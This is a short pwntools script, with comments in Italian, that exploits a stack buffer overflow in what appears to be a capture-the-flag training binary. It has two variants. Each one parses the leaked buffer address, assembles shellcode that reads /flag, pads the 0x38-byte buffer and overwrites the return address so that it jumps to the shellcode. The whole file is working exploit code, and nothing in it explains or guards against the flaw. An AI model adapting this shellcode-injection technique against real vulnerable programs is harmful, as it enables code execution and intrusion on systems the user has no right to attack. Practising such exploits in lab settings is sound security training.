from pwn import *

context.arch = 'amd64' #da mettere sempre con shellcode
elf = ELF("/challenge/toddlerone-level-2-0")
p = elf.process(setuid=False) 

#dim del buffer da ghidra 0x38
buff_size = 0x38

#buff_addr preso dal log (scritto a mano non va)
#a memoria, scorro fino a... e poi faccp il decode
p.recvuntil(b"The input buffer begins at 0x")
buff_addr = p64(int(p.recvuntil(b',').decode()[:-1],16))


SHELLCODE = asm(shellcraft.cat('/flag')) #creo la shellcode.  --> evito context.arch all'inizio (..., arch='amd64')

#indirizzo shellcode non lo da lui, peró disabilita controlli
#PADDING = b'A'*(buff_size-len(SHELLCODE))
#PAYLOAD = SHELLCODE + PADDING +  buff_addr

PADDING = b'A'*(buff_size - len(SHELLCODE))
PAYLOAD = SHELLCODE + PADDING + buff_addr


p.sendlineafter(b'Payload size: ',f"{len(PAYLOAD)}") 
p.sendlineafter(b'Send your payload ',PAYLOAD)

p.interactive()


#####################################################################
#. FUNZIONANTE SOLO PERCHE BUFFER TROPPO PICCOLO ALL'ESAME USO SOPRA#

from pwn import *

context.arch = 'amd64'
elf = ELF("/challenge/toddlerone-level-2-0")
p = elf.process() # Nota: setuid=False potrebbe darti problemi di permessi per la flag vera, meglio toglierlo se vuoi la flag o usare GDB per debuggare.

# 1. Recupero l'indirizzo base dello stack (come intero)
p.recvuntil(b"The input buffer begins at 0x")
buff_addr_int = int(p.recvuntil(b',').decode()[:-1], 16)
log.info(f"Buffer address: {hex(buff_addr_int)}")

# 2. Configurazione
buff_size = 0x38  # 56 bytes
ret_addr_size = 8 # 64-bit address

# 3. Calcolo dove sarà la shellcode
# La metteremo DOPO il return address.
# Quindi: IndirizzoInizioBuffer + DimensioneBuffer + DimensioneRetAddr
shellcode_addr = buff_addr_int + buff_size + ret_addr_size

# 4. Creazione Payload
# SHELLCODE (Nota: qui 'sub rsp' non è strettamente necessario ma male non fa)
SHELLCODE = asm(shellcraft.cat('/flag'))

# PADDING: Riempiamo tutto il buffer fino all'orlo
PADDING = b'A' * buff_size

# PAYLOAD: Padding + Indirizzo Calcolato + Shellcode
PAYLOAD = PADDING + p64(shellcode_addr) + SHELLCODE

# 5. Invio
p.sendlineafter(b'Payload size: ', f"{len(PAYLOAD)}") 
p.sendlineafter(b'Send your payload ', PAYLOAD)

p.interactive()